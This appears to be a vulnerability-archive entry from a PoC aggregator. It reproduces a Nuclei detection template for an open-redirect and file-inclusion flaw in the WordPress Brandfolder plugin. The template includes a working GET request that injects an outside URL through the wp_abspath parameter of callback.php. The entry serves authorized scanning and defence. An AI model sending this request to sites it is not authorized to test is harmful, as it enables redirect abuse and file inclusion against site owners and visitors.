---
title: 'brandfolder-open-redirect: WordPress Brandfolder - Open Redirect (RFI & LFI)'
cve: ''
severity: 中危
type: ''
vendor: wordpress
product: WordPress Brandfolder
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/wordpress/brandfolder-open-redirect.yaml
biupoc_url: https://poc.biu.life/ti/PfxivBLQKeWhtdyelHkljAekG1G8lfYYE4D1a5WBaodNYN0hKjjNDIkXzRy9atNYIaLpEfqL3C85cINqnclSNElJNML41UvG3Tj2YDmJ9cMkZFmVaLs
references:
- https://s4e.io/tools/wordpress-brandfolder-open-redirect
- https://www.exploit-db.com/exploits/39591
- https://www.invicti.com/web-application-vulnerabilities/wordpress-plugin-brandfolder-digital-asset-management-simplified-local-remote-file-inclusion-3-0
- https://wpscan.com/vulnerability/f850e182-f9c6-4264-b2b1-e587447fe4b1/
- https://www.acunetix.com/vulnerabilities/web/wordpress-plugin-brandfolder-digital-asset-management-simplified-local-remote-file-inclusion-3-0/
- https://newreleases.io/project/github/projectdiscovery/nuclei-templates/release/v8.5.6
- https://www.wordfence.com/blog/2025/10/how-to-find-local-file-inclusion-lfi-vulnerabilities-in-wordpress-plugins-and-themes/
---

# brandfolder-open-redirect: WordPress Brandfolder - Open Redirect (RFI & LFI)

> 数据来源：[BiuPoC](https://poc.biu.life/ti/PfxivBLQKeWhtdyelHkljAekG1G8lfYYE4D1a5WBaodNYN0hKjjNDIkXzRy9atNYIaLpEfqL3C85cINqnclSNElJNML41UvG3Tj2YDmJ9cMkZFmVaLs) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：中危
- **影响产品**：WordPress Brandfolder
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

WordPress Brandfolder is vulnerable to remote/local file inclusion and allows remote attackers to inject an arbitrary URL into the 'callback.php' endpoint via the 'wp_abspath' parameter which will redirect the victim to it.

## PoC

```yaml
id: brandfolder-open-redirect

info:
  name: WordPress Brandfolder - Open Redirect (RFI & LFI)
  author: 0x_Akoko
  severity: medium
  description: |
    WordPress Brandfolder is vulnerable to remote/local file inclusion and allows remote attackers to inject an arbitrary URL into the 'callback.php' endpoint via the 'wp_abspath' parameter which will redirect the victim to it.
  reference:
    - https://www.exploit-db.com/exploits/39591
    - https://wpscan.com/vulnerability/f850e182-f9c6-4264-b2b1-e587447fe4b1
  metadata:
    max-request: 1
  tags: wp,brandfolder,edb,wpscan,wp-plugin,redirect,rfi,wordpress,lfi,vuln

http:
  - method: GET
    path:
      - "{{BaseURL}}/wp-content/plugins/brandfolder/callback.php?wp_abspath=https://interact.sh/"

    matchers:
      - type: regex
        part: header
        regex:
          - '(?m)^(?:Location\s*?:\s*?)(?:https?://|//)?(?:[a-zA-Z0-9\-_\.@]*)interact\.sh.*$'
# digest: 4a0a00473045022100f44384c9440349774fe89beef7d707faf213c5290f8f4207847ca3b0129de9a502202216d31a23cd236daf92f1861a5e060c657184daccfbcce8bf4e9f6c64d47ead:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_brandfolder-open-redirect-wordpress-brandfolder-open-redirect-rfi-lfi.yaml`](../../pocs/2025/2025_brandfolder-open-redirect-wordpress-brandfolder-open-redirect-rfi-lfi.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/wordpress/brandfolder-open-redirect.yaml
- https://s4e.io/tools/wordpress-brandfolder-open-redirect
- https://www.exploit-db.com/exploits/39591
- https://www.invicti.com/web-application-vulnerabilities/wordpress-plugin-brandfolder-digital-asset-management-simplified-local-remote-file-inclusion-3-0
- https://wpscan.com/vulnerability/f850e182-f9c6-4264-b2b1-e587447fe4b1/
- https://www.acunetix.com/vulnerabilities/web/wordpress-plugin-brandfolder-digital-asset-management-simplified-local-remote-file-inclusion-3-0/
- https://newreleases.io/project/github/projectdiscovery/nuclei-templates/release/v8.5.6
- https://www.wordfence.com/blog/2025/10/how-to-find-local-file-inclusion-lfi-vulnerabilities-in-wordpress-plugins-and-themes/
